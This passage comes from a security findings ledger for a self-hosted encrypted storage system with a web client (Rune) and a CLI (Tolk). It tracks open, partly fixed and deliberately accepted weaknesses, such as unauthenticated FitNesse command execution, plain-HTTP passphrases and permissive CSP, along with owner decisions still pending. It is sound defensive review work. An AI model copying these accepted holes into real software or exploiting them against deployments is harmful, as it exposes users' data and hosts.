| R9-RUNE-6 | Medium | Fix if cheap | reviewer | Calls: two entries at once leave a microphone or camera running, "Join" switches the camera on by the caller's choice, and signals are taken from members who are not in the call |
| R10-RUNE-3 | Medium | Fix if cheap | coordinator | The top header of Rune is 865 px wide in a room with every feature, so it overflows below 865 px (by 104 px at 761 px, by 65 px at 800 px) and the page with it |
| R10-RUNE-5 | Medium | Owner decision | checked twice | Move out of a chamber into a plain room has no confirmation, while the note for Copy decided one |
| R9-RUNE-7 | Low | Fix if cheap | reviewer | The end of a Session: `sessionEnded()` is not bound to the Session which ended, the socket's retry does not look at a logout, a logout keeps screen and keys until the stone answers, and the state of the notifications outlives it |
| R9-RUNE-8 | Low | Owner decision | checked twice | Rune can not claim a new stone: it has no field for the claim code |
| R9-RUNE-9 | Low | Accept (proposal) | plausible | A drag from another page posts a message or moves a file without a question |
| R10-RUNE-1 | Low | Fix if cheap | reviewer | Rune sets `progress.recovered = true` before it keeps the new recovery code: if showing the code throws, the Member never sees it |
| R10-RUNE-4 | Low | Fix if cheap | plausible | On a phone (390 px) the Documents pane overflows sideways: the editor runs off the right edge and the head buttons are cut |
| R10-RUNE-6 | Low | Fix if cheap | checked twice | messages.json says file names are limited to 75 characters, which the stone does not (512), and its pattern misses the message for a copy and for a moved object |
| R10-RUNE-7 | Low | Fix if cheap | reviewer | Changing the ask pace, or closing the dialog, while a status round is in flight starts a second polling chain which never stops |
| R10-RUNE-8 | Low | Fix if cheap (a miss) | reviewer | MISS of R-DOCS-1: the cost gate of vector V42 (500 ms and 100 MB for a merge of a 260,000-line fence) fails on ordinary hardware, and, being part of `npm run build`, fails the whole Maven build of Rune with no defect of the product |
| R10-RUNE-9 | Low | Fix if cheap | reviewer | "New folder" (and the renames of a file and of a room) use the blocking `prompt()`: where a browser suppresses it nothing happens, and no name rule is shown |
| R9-RUNE-10 | Info | Fix if cheap | reviewer | Small items of Rune |

Carried over, open or partly fixed:

| ID | Severity | Status | Relevance | Title |
|---|---|---|---|---|
| WEB-3 | Low | Open **2026-12-13:** REVIEW_MISTRAL.md RUNE4 (Info) found the status-key half again (`stones.ts` :19-33, plain localStorage under `KEY + memberId`, read by us); it survives logout and restart. Close it names: sessionStorage, or seal under the account key and clear at logout. Not a new row. **2026-12-10:** found again (R9-RUNE-10 i). | Accept | Session token (and the status keys of other stones) in web storage, readable by any script of the origin |
| WEB-4 / R2-HTTP-10 | Low | Open **2026-12-10:** found again. | Owner decision | CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything |
| AUTHZ4-8 / RUNE4-3 | Low | Partly (2192daf2); rest: where the browser has not granted reading the clipboard the close empties it anyway (a decision: the secret is the greater harm), and the invite link and the status key use the clipboard directly | Accept | Rune's clearing of a copied recovery code can fail silently and wipes unrelated clipboard content |

Accepted (a limit which is written down, by design, or accepted by the owner or by the small-group lens):

| ID | Severity | Why | Title | Where |
|---|---|---|---|---|
| AUTHZ4-2 | Medium | Accepted (small groups: needs a hostile Member writing entries by hand) | A WRITE Member adds calendar entries for other people and room-wide days off: the stone checks only the kind, Rune places every entry by the people named in it | webui/src/features/calendar-kinds.ts; components/calendar-pane.ts:861-917; FeatureManager.java:389-395 |
| RUNE4-1 | Medium | Accepted (small groups: hostile Member needed) **2026-12-10:** found again, and one entry which throws takes the whole calendar: R9-RUNE-3. | Repeating calendar events written by one Member freeze every Member's Rune for tens of seconds after each login, every 30 minutes and after each change | webui/src/features/calendar.ts:116-133, 580-621; reminders.ts:56-124 |
| WEB-2 | Low | Accepted (small groups: hostile Member needed) | Calendar export and re-export pass a peer's unknown iCalendar lines through unchanged (ATTACH, URL, VALARM with ACTION) | eds-quarkus/src/main/webui/src/features/calendar.ts (parseEvent, export) |
| RUNE4-7 | Low | Accepted (small groups: hostile Member needed) | The location pane reads every track entry of the last day, and a READ Member can add them without limit | webui/src/components/location-pane.ts:72-73; features/declarations/location.json |
| F4-3 | Low | Accepted (small groups: hostile Member needed). parked fix 6b0dc415 **2026-12-11 (T3):** Tolk side removed with `features`; the row stays for Rune. **2026-12-10:** the Tolk side is outside its three tasks (R9-TOLK-9). | Rune and Tolk read the same entry differently: a position's `at` (Rune `Date.parse`, Tolk RFC 3339), and numbers beyond float64 and deep nesting (Tolk fails, Rune reads) | webui/src/features/location.ts:28; eds-cli/internal/features/location.go:38 |
| F4-4 | Low | Accepted (small groups: hostile Member needed). parked fix 1eb1433e **2026-12-11 (T3):** Tolk side removed with `features`; the row stays for Rune. **2026-12-10:** the Tolk side is outside its three tasks (R9-TOLK-9). | The same RRULE repeats differently in Rune and Tolk: INTERVAL, COUNT and UNTIL are read by different rules (`INTERVAL=2.9`, `COUNT=1e3`, `UNTIL=20261231X`) | webui/src/features/calendar.ts:242-250; eds-cli/internal/features/calendar.go:333-339 |
| NAMES-CHAMBER-1 | Low | Accepted (owner, 2026-12-07). Closed 2026-12-11 (T2): Tolk no longer works with chambers or their names, so its dot rule in a chamber is no longer an issue; what remains of the name rule is Rune and the stone **2026-12-10:** Tolk does not encrypt the names at all (R9-E2E-1), and is not meant to work with chambers (owner; R9-TOLK-9): the Tolk half of this row closes when Tolk refuses them. | A chamber name (ciphertext to the stone) is checked by no rule of the stone: Rune refuses hidden text, stacks of marks, tags, characters the stone refuses and a name too long for the stone before it seals one (the stone's rule and Rune's share `name-vectors.txt`), but Tolk checks only the dot rule, a chamber has no look-alike Name Key (no skeleton), and a client which does not check can store a name Rune would refuse | eds-quarkus/src/main/webui src/e2e/name-rules.ts, name-vectors.txt, names.ts (`protectName`); eds-cli service/files.go (`CheckName`) |
| CLIENT-BUSY-2 | Info | Accepted (small groups: client behaviour under a busy stone; proposal, the owner may overrule) | What the repeat of a busy answer in Rune and Tolk does not cover: it is tested by fakes only (no client load test, the flow meets no busy answer, no browser saw it), only seven sentences of the stone are matched, a failed chamber upload which is cleaned up after a log out leaves its empty entry | eds-quarkus/src/main/webui/src/busy.ts, busy.json, media.ts; eds-cli/internal/client/busy.go |

### Tolk

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-TOLK-9 | Medium | Decided (owner, 2026-12-10): three tasks; files only | coordinator | Tolk as it is built does more than its three tasks and less than the third: what is outside them, and what is missing |
| R9-TOLK-4 | Low | Owner decision | reviewer | Acts which can not be undone answer their own question with yes whenever the standard output is no terminal |
| R9-TOLK-5 | Low | Fix if cheap | reviewer | The container and the agent: a change of the container is read, changed and written without a lock; two logins at once leave an agent which keeps the open container after `tolk logout`; Sessions stay alive on the stone |
| R9-TOLK-7 | Low | Accept (proposal) | reviewer | A stone or a proxy which stalls can hang Tolk: WebSocket writes have no deadline, the CONNECT to a proxy does not follow its context, and the paging loops trust the stone |
| R9-TOLK-11 | Low | Fix if cheap | checked twice | Tolk keeps a copy of Rune's German catalog which has drifted: `TestCopiesMatchRune` fails |
| R9-TOLK-8 | Info | Fix if cheap | reviewer | Small items of Tolk |

Carried over, open or partly fixed:

| ID | Severity | Status | Relevance | Title |
|---|---|---|---|---|
| CLI-2 | Medium | Partly (002936da, 07b4599e); rest: T2-1, reduced not fixed (Tolk names the environment's proxy in the plain-http warning; the passphrase still goes through it) **2026-12-10:**  **2026-12-11 (T6f):** the warning now names HTTP_PROXY or http_proxy and NO_PROXY or no_proxy (German too); `tolk status` alone does not warn; the transport stays as the owner decided.. | Owner decision | Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear |
| AUTHZ4-9 | Low | Open (parked fix) | Owner decision | Tolk reads a group- or world-readable TOLK_PASSPHRASE_FILE with only a warning |
| T2-1 | Low | Partly (reduced, not fixed; owner, 2026-12-07: Tolk names the environment's proxy in the plain-http warning at register, `update --url` and once per `tolk login` (`accept` was deleted with T4, 2026-12-11); the agent keeps the environment of its start; NO_PROXY is documented); rest: the passphrase still goes through the proxy unless the user acts **2026-12-10:** see R9-TOLK-7 (b). | Owner decision | Tolk sends the passphrase in clear through the proxy of the environment to a plain-http stone that is not on loopback |
| CLI-6 | Info | Partly (002936da); rest: see details **2026-12-10:** the reviewer found a kernel check of the peer on Linux and macOS and none on Windows. | Accept | Tolk agent has no peer check; same-user processes get sessions and E2E account keys |

Accepted (a limit which is written down, by design, or accepted by the owner or by the small-group lens):

| ID | Severity | Why | Title | Where |
|---|---|---|---|---|
| ACCESS-1c | Info | Accepted (small groups: the stone refuses what is not allowed, nothing is at risk; proposal, the owner may overrule) **2026-12-11 (T3):** the Tolk half (the room administration in the TUI) is deleted; the rest is Rune and the stone. **2026-12-10:** the administration of rooms in the TUI is outside the three tasks (R9-TOLK-9); the settings are the third. | Tolk's TUI offers the keys of room administration and the edit of the settings to every administrator by role, the stone refuses them for one who is not the Stone Administrator or the administrator of the room (Rune shows them by role and mark since 2026-12-08, Tolk's confirmation text was corrected, its keys were not changed) | eds-cli/internal/tui (rooms.go, the settings screen) |

### Operations and build

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-OPS-1 | Medium | On hold (owner, 2026-12-13: waits for Tolk) | checked twice | `eds.sh` speaks plain HTTP to the stone only, so it can not start, see or key a stone which serves HTTPS, the setup RUNNING.md gives for it |
| R9-OPS-2 | Medium | On hold (owner, 2026-12-13: waits for Tolk) | checked twice | The CI build is a weaker gate than the local one and can pass with nothing scanned; it never builds, tests or scans Tolk; its token is not restricted |
| R10-OPS-3 | Medium | Owner decision (Codex rated it High) | reviewer | A restore of the database reopens the stone with the access of the day of the backup: nothing in the runbook keeps it closed until revocations since then are reconciled |
| R9-OPS-3 | Low | Fix if cheap | checked twice | `eds-core` is compiled and unit-tested against Hibernate ORM 6.6.40 and shipped on 7.4.9 |
| R9-OPS-4 | Low | Fix if cheap | reviewer | The test stones of a build with tests listen on every interface, and need no claim code |
| R9-OPS-5 | Low | Owner decision | reviewer | There is no way to make a release which can be repeated or checked, and the one in the pom probably no longer works |
| R10-OPS-1 | Low | On hold (owner, 2026-12-13: waits for Tolk) | reviewer | `eds.sh start` always publishes host port 8443, also without HTTPS, and fails cryptically when it is taken |
| R10-OPS-4 | Low | Owner decision (a release checklist) | reviewer | What the release must record about the deployed traffic path: the TLS endpoint, the proxy boundary, grants kept out of proxy logs, capacity measurements, recovery codes in support workflows, and the time mapping across a daylight-saving change |
| R9-OPS-7 | Info | Fix if cheap | reviewer | A claim which is sent while the stone is still starting is answered "Invalid credentials" with no word that sending it again helps; the health check says "ready" before the claim gate is set |
| R9-OPS-6 | Info | Fix if cheap | reviewer | Small items of the scripts, the build and RUNNING.md |
| R10-OPS-2 | Info | On hold (owner, 2026-12-13: waits for Tolk) | reviewer | `masterkey finish` replaces the MasterKey file in two separate `mv` steps: an interrupt between them leaves the stone locked with no MasterKey file |

Carried over, open or partly fixed:

| ID | Severity | Status | Relevance | Title |
|---|---|---|---|---|
| R2-OPS-2 | Medium | Partly (f4b07f46); rest: OPS4-5 | Accept | eds.sh fitnesse start runs FitNesse on every interface without authentication, which allows remote command execution as the developer |
| HTTP4-3 / OPS4-2 | Medium | Partly (e42c5585, 6cdf603a); rest: see details | Accept | The nginx template spools any anonymous body up to 1100 MB to disk before the stone refuses it at 16 MiB |
| OPS4-3 | Medium | Partly (fa5e8549, aa4c4c1d); rest: TOPIC6-6 | Accept | stone help masterkey tells every stone to run masterkey generate --next; each gets a different next MasterKey and all but one lock at the take-over |
| R6-BBOX-11 | Low | Open **2026-12-10:** and what the ceiling does not count: R9-FEAT-1. | Owner decision | The storage ceiling does not know the disk: the default of 250 GiB is above a small volume, and PostgreSQL then fails everything |
| GATE-1 | Low | Open **2026-12-10:** the date it names is today. | Fix if cheap | Grype's vulnerability database may be too old for the next gate runs: the one in use is of 2026-12-05 (3 days old on 2026-12-08) and Grype's default maximum age is 5 days (not verified), so after about 2026-12-10 every Grype scan of the SBOM step (Maven, Rune's npm, the images and Tolk) may refuse offline and fail the DoD, a failure which is no finding |
| OPS3-2 | Low | Partly (e96ce24a); rest: OPS4-5 | Accept | FitNesse's replace responder writes pages without authentication despite the secure-write marks; COMMAND_PATTERN injection survives the lock-down |
| T2-2 | Low | Partly (53e543f0); rest: see details | Accept | ScriptsProxyTest checks four fixed files and narrow URL forms, and does not check the value of --noproxy |
| TOPIC6-3 | Low | Partly (aa4c4c1d); rest: NEW-10 **2026-12-13:** REVIEW_MISTRAL.md TOLKOPS4 (Low): `stone check` tests the mode of the MasterKey files but not their owner (stone :1394, :1407, find -perm only; read by us), so a root-owned 0600 `masterkey.next` passes and locks the stone at the take-over; this is the remainder named here (NEW-10). | Accept | 'readable only by its user' does not give the mode or the owner the container needs |
| R5-BBOX-13 / R8-BBOX-10 | Info | Open **2026-12-13:** REVIEW_MISTRAL.md (TOLKOPS1, Low, run by the reviewer) found it open at all four sites (eds.sh :1388, :1424; stone :1992, :2035: `printf` with `%s`, which we read again) and its guard wider than the row says: a TAB, a newline or any control character in the admin account (or the claim code) breaks the MasterKey request, answered "no answer from EDS (?)" at the claim and unlock moments; the guard (eds.sh :1337, :1381) refuses only quote and backslash. Reported and confirmed by us in the code; the run is the reviewer's. Close: build the body with `jq -n`, or refuse every character below 0x20 and DEL. Operations are on hold until Tolk is final (owner, 2026-12-13). | Accept | The scripts eds.sh and `stone` build JSON by string concatenation: an account name with a quote or backslash breaks the request |

Accepted (a limit which is written down, by design, or accepted by the owner or by the small-group lens):

| ID | Severity | Why | Title | Where |
|---|---|---|---|---|
| F4-2 | Medium | Accepted (small groups: developer tooling only). parked fix 5c81a19e | FitNesse started by eds.sh: while the developer's browser holds the login, any web page can save a page with a COMMAND_PATTERN and run it, so a page visited in that browser runs commands as the developer | eds.sh:1116 (`-a` Basic login); eds-testing/plugins.properties (`saveData`, `test` on); RUNNING.md:1648 |
| OPS-2 | Low | Accepted (small groups: operations, parked) **2026-12-10:** found again (the runroot under /tmp without a check of the owner; `clean` runs `podman system reset`, R9-OPS-6). | eds.sh and container-store.sh do not check the ownership or mode of what they use in /tmp | accessories/podman/container-store.sh, eds.sh |
| OPS-3 / R6-BBOX-13 | Low | Accepted (small groups: operations, parked) **2026-12-10:** found again (the log holds the claim code of a new stone). | eds.sh creates the logs directory and log files readable by other users; eds.env mode is neither set nor checked | eds.sh (logs directory), accessories/podman/logs |
| OPS-4 / R6-CRYPTO-16 / R6-BBOX-15 / R8-BBOX-5 | Low | Accepted (small groups: operations, parked) **2026-12-10:** found again. | Container hardening is minimal (default capabilities, writable root file system, writable jar, unpinned base image, no process-level flags) | accessories/podman/Containerfile |
| OPS-5 / R2-OPS-8 / R5-BBOX-6 / R5-BBOX-7 | Low | Accepted (small groups: build tooling only; the Go scan exists since 2026-12-08, its findings in the Go standard library only block from Go 1.26.9) **2026-12-10:** found again; the CI part is R9-OPS-2; this host builds Tolk with go1.26.8, so the record of the Go standard library does not fail. | Supply chain gaps: no Maven wrapper checksum, unverified Node download, CI actions not pinned, no toolchain line for Go; the Tolk binaries are scanned by `./eds.sh build --sbom` and the findings of the Go standard library are recorded, not failing, while the Go which builds them is older than 1.26.9 | .github/workflows/build.yml, eds-cli/go.mod, mvnw, eds.sh (`sbomChecks`), accessories/sbom-record.sh |
| OPS4-4 | Low | Accepted (small groups: operations, parked) **2026-12-10:**  **2026-12-11 (T8):** the stones view has a hint which covers trusting everybody (0.0.0.0/0); no rule.. | stone check reports [OK] for trusted-proxy lists which trust everybody or every process of the host (0.0.0.0/0, ::/0, ::ffff:127.0.0.1, own address) | accessories/podman/stone:1179-1204 trustsThisHost; SourceFilter start warning |
| OPS4-5 | Low | Accepted (small groups: developer tooling only) | FitNesse's saveAccount responder writes a password file into eds-testing/ without the login; the lock-down list and eds.sh's check don't cover it | eds-testing/plugins.properties:9; eds.sh:1092 |
| NEW-5 | Low | Accepted (small groups: operations, parked) | The stone script's apiUrl with an IPv6 bind address builds an invalid URL (no brackets) | accessories/podman/stone:150-164 (bindAddress, localAddress, apiUrl) |
| NEW-10 | Low | Accepted (small groups: operations, parked) **2026-12-13:** found again by REVIEW_MISTRAL.md TOLKOPS4 (confirmed by us in the code: stone :1394 and :1407 check the mode only); close: flag a MasterKey file whose owner is not `$(id -u)`. | stone check does not test the owner of masterkey.next: a copy owned by another user is unreadable in the container and the stone runs without a next source | accessories/podman/stone:1188-1193 (check); eds-core/.../managers/MasterKeyManager.java:269-281 |
| R6-BBOX-4 / R8-BBOX-2 | Low | Accepted (small groups: operations; the owner may raise it: for a family stone with no one watching, one flag closes it) **2026-12-10:** found again. | No supervision of the container: a crash or an OOM kill leaves the stone down until somebody notices | accessories/podman/stone :1328 (`podman run -d`, no `--restart`, no `--health-on-failure`), :1564-1570 (unit: `Type=oneshot`, `RemainAfterExit=yes`, `Restart=on-failure` only retries the start); Containerfile HEALTHCHECK marks unhealthy, nothing acts on it |
| R6-BBOX-10 / R8-BBOX-3 | Low | Accepted (small groups: operations; documentation and templates only; regression of 703ce1c1) | The proxy templates add no HSTS header, although RUNNING.md and SECURITY.md say the proxy adds it | accessories/podman/stone helpProxy (nginx: no `add_header`, port 80 does `return 301`; Caddy: no `header Strict-Transport-Security`); SecureTransport (HSTS only when `request.isSSL()`); RUNNING.md :1193; SECURITY.md :403 |
| OPS4-7 | Info | Accepted (small groups: operations, parked) | The scripts strip every blank from an operator-chosen claim code; the stone trims only, so a code with an inner space can't be claimed with masterkey load | accessories/podman/stone:1685; eds.sh:1247; ClaimCode.java:253 |
| OPS4-10 | Info | Accepted (small groups: build tooling, parked) | The image build can't work offline: --no-cache and apk upgrade --no-cache need the Alpine mirrors, and nothing says so | eds.sh:311; accessories/podman/Containerfile:35 |
| OPS4-11 | Info | Accepted (small groups: build tooling only) | The CVE suppressions of .grype.yaml no longer match anything, so they can't be told from live ones | .grype.yaml |
| TOPIC6-6 / R6-CRYPTO-6 | Info | Accepted (small groups: several stones on one database, operations, parked) **2026-12-10:**  **2026-12-11 (T8):** the stones view hints at the cause; no rule.. | Nothing tells the operator early that a stone has a different next source | accessories/podman/stone:1175-1181 (stone check); MasterKeyManager.java:365-370 (refreshVersions); StatusManager.java:286-287 |
| R6-HTTP-14 | Info | Accepted (small groups: operations; the deployment (TLS in the stone or at a proxy) is undecided) **2026-12-10:** the certificate is not checked for its dates either: R9-HTTP-7 (a). | The TLS certificate is read at the start only, and a vanished WebSocket client stays present for five minutes | application.properties :67-69 (`quarkus.http.ssl.certificate.files`, no `certificate.reload-period`), `quarkus.http.idle-timeout=5M`; SocketEndpoint (no ping / pong) |
| R6-BBOX-17 | Info | Accepted (small groups: operations; the name is the stone's own (`STONE_NAME`)) | `stone start` removes any stopped container with the container name | accessories/podman/stone :1318 (`podman rm "${name}"`, no label check) |
| GATE-2 | Info | Accepted (small groups: build tooling only; proposal, the owner may overrule) | The gate tools of 2026-12-08 (the flow step, the SBOM record) were tested on this machine only: not under bash 3.2 or BSD `sort` (macOS), not through shellcheck, and the SBOM step (`--sbom`) has not run end to end since the record was added; the complete `./eds.sh build --test` with the flow step ran green in gate E (2026-12-09); a few small leftovers | accessories/test/flow-gate.sh; eds.sh (`flowStep`, `sbomChecks`); accessories/sbom-record.sh |

### Documents

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-DOC-1 / R6-BBOX-9 / R8-BBOX-7 | Medium | Owner decision | checked twice | The README promises more than the stone does: "sees only ciphertext", "every row is sealed", "the MasterKey source, removed after start", "scanned in every build" |
| R10-DOC-1 | Low | Fix if cheap | reviewer | The documents must suffice to rebuild the stone (owner, 2026-12-12): the design documents still name findings and tickets (SECURITY.md about 60 ids, PLAN.md about 19), and no check proves the goal |
| R9-DOC-2 | Low | Fix if cheap (the TOLK.md part is closed by T0; open: SECURITY.md, PASSPHRASE.md, RUNE.md, README) | reviewer | Sentences of the design documents which the code contradicts, and status lines which say "done" of the clients |

### The website (repository `eds-website`)

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-WEB-1 | Info | For the launch of 2.0 | checked twice | The website is the page for the day EDS 2.0 is final: what must be true on that day for it to speak the truth |
| R9-WEB-3 | Info | Fix if cheap | checked twice | Small items of the website |

## Owner decisions waiting

Nothing here is decided; until the owner decides, the safest minimal behaviour stays (`ITERATIONS.md`, section 9).

**New, from 2026-12-10**

- **Raised by the reviews of 2026-12-13 (REVIEW_MISTRAL.md, REVIEW_CODEX.md; section "The two external reviews of 2026-12-13").** For the owner: (1) the rule of corroboration for a self-lock of the MasterKey (R10-CRYPTO-1); (2) the wording of the confidentiality promise and the integrity statement in the README, and whether SECURITY.md gets the table of stored capabilities which the Codex review asks for (R9-DOC-1 (e), (f)); (3) whether 2.0 needs an isolated restore phase in the runbook and a restore drill, or a written limit (R10-OPS-3); (4) which items of the deployed-traffic checklist are release evidence (R10-OPS-4); (5) whether a shared transaction outcome handler and the split of AbstractManager and SocketHub are wanted at all, and when (R10-CODE-1); (6) with R9-AUTHZ-2, the authorization matrix; (7) whether the passphrase floor may be lowered (R10-AUTH-1: the documents say never). Two misses of recent changes are rows: R10-RUNE-8 (the V42 cost gate of R-DOCS-1 fails `npm run build` on slow hardware) and R10-FEAT-1 (the reserved feature names exist only in Rune's test, 4919eeaf).
- **State of the work 2026-12-13 (read from `git log 511b17fa..HEAD` and the tickets).** Merged: R-DOCS-1 Stage A part 2 (merge on save) and R-PANES-3 stage 1 (rails; the rows R10-RUNE-3 and R10-RUNE-4 are measurements of the rails); R-COPY-1 (23dc9b6e: Copy between rooms, with a confirm for every chamber source into a plain room); R9-E2E-4 (d) (a355258a: the object id in the sealed context of file and thumbnail content; what remains with the stone is the pairing of a name with its content, and entries have the same weakness); R10-RUNE-2 (a76068ae: a refresh in flight no longer asks for the room the member is leaving; the row is closed and leaves the file). Not merged, in progress: R10-DATA-2 (B plus C) and R10-DATA-3 (option B, reorder), both implemented and in correction rounds, rows R10-DATA-2 and R10-DATA-3; R-DEVKEY-1 (the account key on a device which loses its browser storage; worktree, 4 h) and R-DEVKEY-2 (adding a device without the recovery key: a design note, about 67 hours, D2, D3, D8 and D9 decided, D1 and D4 to D7 on their defaults; builds on R-DEVKEY-1). Still open: R10-RUNE-5 (a move out of a chamber into a plain room asks for nothing, while Copy now asks). R9-E2E-7 is a change of the stone with its own ticket: it refuses clear content and entries without the EDSE header in a chamber, and its own copy or move between a chamber and a room, also the same chamber; 15 minute load test.
- **Decided 2026-12-13: Rune and Tolk handle chambers autonomously (principle).** A passphrase prompt is an opt-in for security-minded people, never the default. Reason: a chamber must work for people who do not think about it; what needs a prompt at every chamber is not offered by default.
- **Decided 2026-12-13: a stone which lies about a chamber is a written limit for Rune (R9-E2E-3, R9-E2E-3b, R9-E2E-4 a and b).** Rune is served by the stone, so a client served by the stone is as honest as the stone (SECURITY.md already said so), and Rune restarts often and loses its browser memory, so nothing may depend on it beyond what the stone answers. Built and enough for an honest stone: the chamber flag from the stone with the cross-check against the shared value (R9-E2E-6, merged), and the remembering of the first key seen for a Member (kept, now said in SECURITY.md). Not done, and E2E.md lists them as considered: a list of chambers in the vault (a replace of the vault needs the passphrase, so every chamber would ask for it, against the principle above; the alternative is a value the Session may write, a change of the stone) and the signature of an administrator over the kind (rejected for 2.0). R9-E2E-3 and R9-E2E-3b are labelled Decided for Rune. The Tolk part moves into T9: Tolk keeps its own list of chambers in its own encrypted container and needs no prompt; the defence matters for a client which does not take its code from the stone (Tolk, a future phone app).
- **Decided 2026-12-13: what remains of R9-E2E-4.** (c) `tolk key accept` falls away with Tolk's deleted chamber commands and returns with T9. (e) The keys of a chamber are wrapped with P-384 alone, a room's keys with ML-KEM-1024 and P-384: said in SECURITY.md and E2E.md (the README does not claim otherwise), the hybrid suite stays with PQC-1. (d) The object id in the context of file content (a stone can serve file A of a chamber as file B) is still open: a sealed-format change, to be decided before the 2.0 freeze; the row stays with relevance Owner decision, with the designer's recommendation (do it before the freeze; after go-live it needs a migration) and a cost of about 8 hours in Rune and the vectors.
- **Decided 2026-12-13: R9-E2E-7 stays as it is** (the stone refuses clear content and entries without the EDSE header in a chamber, and its own copy or move between a chamber and any other Circle; about 6 hours and a 15 minute load test). It is independent of R9-E2E-3 (it protects against clients which do not know chambers, not against a lying stone) and is sequenced with R9-E2E-4 (d), as both touch the chamber write path.
- **On hold 2026-12-13 (owner): R9-OPS-1 and R9-OPS-2, and anything touching `eds.sh`, CI or the scripts, wait until Tolk is finalized,** because Tolk will change the scripts.
- **Fixed 2026-12-12: the socket cap and unsent budget (R9-HTTP-5).** 16 connections per Member (the 17th is refused with SERVICE_BUSY, close 1013) and one budget of unsent characters of the stone, shared per Member. Left as rows: R10-HTTP-1. Settings for cap and budget are for later.
- **Decided 2026-12-12: Rune for the demo on 2026-12-18.** Order: R-CAL-3 (names in the chamber calendar), R-CAL-1 (a multi-day title once, the strip at the top), R-PANES-1 (panes scale), then R-DOCS-1 (documentation as Markdown files, 8 h spike first) and R-TICKETS-1 (ticketing, split 1a/1b; hierarchy and links). Notes: `tickets/rune/`. The owner took the designer's recommendations as the default; adjustments follow once the features can be seen. T10 (Tolk starts stones) is on hold.
- **Decided 2026-12-12: documents and tickets in Rune.** Documentation: ordinary Markdown files in rooms, opened in a pane (view or edit), links relative, `marked` approved as the lexer with conditions, Tiptap decided after Stage A; several people may edit at once, and a save is a save for all (merge on save, never an error); live co-editing (level 3, Yjs) is a follow-on ticket after Stage A (confirmed). Ticketing: a `tickets` feature, 1a (board, detail, comments, status) then 1b (links, hierarchy). Notes: `tickets/rune/R-DOCS-1.md`, `R-TICKETS-1.md`.
- **Decided 2026-12-12: the layout of panes, stage 1 only (R-PANES-3).** Thin rails on the edges list every pane; a click shows or hides a pane; a double-click on a pane's header maximises it (others collapse to rails; Escape or a second double-click restores; not saved). Free tiling, presets and docking stay, so three panes side by side remain possible. Six fixed anchors (IntelliJ-style, stage 2) and overlay panes are declined for now. After Ticketing 1a and the Documents pane.
- **Reviews consolidated 2026-12-12.** An audit of the 744 findings of the scratch reports (`.claude/scratch/review`) against this file and its history found all ledgered or closed except R10-RUNE-1, R10-DATA-1, R10-HTTP-2 and R10-DOC-1 (now rows). Decided by the owner, 2026-12-12: the documents must suffice to rebuild the stone (REQUIREMENTS.md, section 9; R10-DOC-1). The rule "no ticket in a design document" is enforced once the current list of findings is cleared; from then on a ticket comes from a bug or a feature request, and a new build for a vulnerable dependency or container is no new version and needs no ticket (DOD-LEVELS.md, L0). The analyses behind the design of the row seal and of recovery are kept in `tickets/round9/analyses/`.
- **Decided 2026-12-10: Tolk's three tasks** (files, monitoring, configuring; R9-TOLK-9). Tolk works with no features, but with the folders and files stored in rooms (corrected by the owner, 2026-12-11). Open under it: is the code outside the tasks taken out or parked; how a file command names where a file lies, as files are stored in rooms; which settings Tolk sets and which it only explains; which checks of configuration it makes.
- **Open design: end-to-end encryption in Tolk (owner, 2026-12-11: Tolk must work with chambers; an exception to "regular files only", because it needs the encrypted metadata too).** The refusal of chambers (T1, exit 7) is a stop-gap until the design T9 is built, not the end state. The questions of R9-E2E-3 (how a device knows that a room is a chamber) and R9-E2E-4 are its input.
- **Decided 2026-12-10: Rune and Tolk are proofs of concept**, and the website is the page for the day 2.0 is final.
- **A chamber flag on the Circle (R9-E2E-6; proposed by the owner, 2026-12-10).** E2E.md says the variant is chosen at creation and stays, but the stone neither knows nor keeps it. A sealed, unchangeable column would let the stone keep the rule, refuse clear content and clients which do not know chambers, and tell Tolk to stay out. It is a schema change, so it is decided before the model is frozen. It does not answer how a new device knows against a stone which lies (R9-E2E-3).
- **A chamber against a changed stone (R9-E2E-4; the Rune part decided 2026-12-13, see above).** SECURITY.md gives that protection to Tolk alone. Owner, 2026-12-11: Tolk is to work with chambers, so it stays the one client that does not take its code from the stone, and the premise stands once Tolk's E2E (T9) exists. Until then: say "not protected" for 2.0 in that cell, and plan a Rune which is not served by the stone it talks to (a packaged app, a Rune from another origin)?
- **What a chamber promises (R9-E2E-2, R9-E2E-3, R9-E2E-5).** Question (b) is decided 2026-12-13 ("a device which has seen it" is the written limit for Rune; Tolk keeps its own list, T9). Two questions: (b) where does a device learn that a room is a chamber so that the stone can not take it away (the invitation and device links, the vault, a signature of the administrator), or is "a device which has seen it" the written limit; (c) is a key change at every removal a promise (then no front end may remove without it) or a best effort (then E2E.md and TOLK.md say so).
- **Status keys (R9-AUTHZ-2).** The Stone Administrator only, as the documents say, or any administrator, as the code does?
- **What the ceiling counts (R9-FEAT-1).** A limit of Circles per Member, or the wrapped keys counted as stored bytes, or accepted for a group who know each other.
- **Tolk and a script (R9-TOLK-4).** Does an act which can not be undone need `--yes` where nobody can be asked?
- **The first account from Rune (R9-RUNE-8).** A field for the claim code in Rune, or the first step stays with Tolk and the scripts.
- **The README's promise (R9-DOC-1, with R6-BBOX-9).** The sentence with its bounds, or as it stands with a pointer to SECURITY.md.
- **What a release is (R9-OPS-5).** The JAR, the image, the Tolk binaries; where they are published; whether they are signed.

**Carried over** (as written before 2026-12-10; "now" is the behaviour of the tree, "parked" is what `iteration/round-2` would bring)

**Access and accounts**
- Readiness while the stone is locked: report not ready? Now: ready is answered as before (R2-HTTP-7).
- The public OpenAPI document (INPUT-10; the anonymous `/version` tells no database, bd227413). Now: answered to anybody.
- Claim rule: only a login and the MasterKey request claim a fresh stone. Now: so; test stones keep the open claim?
- Passphrase estimator: false refusals near the floors (measured on the estimator of Wave 2 over 20000 samples: 3.2 % of random 15-letter lower-case passphrases at the 64-bit floor, 43 % of random 22-character alphanumerics at the 128-bit MasterKey bar, against 1.6 % and 12 % before it; generated keys pass; EntropyVerifierTest holds the bounds); dense scripts priced at 10 bits a symbol. Accept?
